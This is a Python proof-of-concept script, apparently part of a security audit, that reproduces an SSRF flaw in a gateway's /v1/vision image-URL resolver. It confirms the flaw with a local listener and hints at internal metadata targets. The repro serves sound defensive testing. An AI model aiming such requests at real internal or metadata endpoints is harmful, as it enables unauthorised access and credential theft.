"""C1 — SSRF via /v1/vision. The image-URL resolver fetches any http(s) URL
the caller supplies, server-side, with follow_redirects=True and no allowlist.
We point it at a listener WE control and confirm the gateway called it.

Run (server must be up):  uv run python repro/ssrf_vision.py
"""
import os, threading, http.server, socket, json, urllib.request

HITS = []
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        HITS.append(self.path)
        self.send_response(200); self.send_header("Content-Type","image/png")
        self.end_headers(); self.wfile.write(b"\x89PNG\r\n")  # fake image bytes
    def log_message(self, *a): pass

srv = http.server.HTTPServer(("127.0.0.1", 0), H)
port = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()

target = f"http://127.0.0.1:{port}/internal-metadata-would-go-here"
body = json.dumps({"prompt": "describe", "image": target, "provider": "gemini"}).encode()
headers = {"Content-Type": "application/json"}
key = os.environ.get("KEY")  # data plane now requires auth (finding A1)
if key:
    headers["Authorization"] = f"Bearer {key}"
req = urllib.request.Request("http://127.0.0.1:8111/v1/vision", data=body, headers=headers)
try:
    urllib.request.urlopen(req, timeout=15)
except Exception:
    pass  # provider call fails on mock key AFTER the fetch; we only care about the fetch

print(f"C1  attacker-chosen URL: {target}")
print(f"C1  listener hits: {HITS}")
print(f"C1  ssrf_ok={bool(HITS)} (gateway fetched an attacker-controlled URL server-side)")
srv.shutdown()
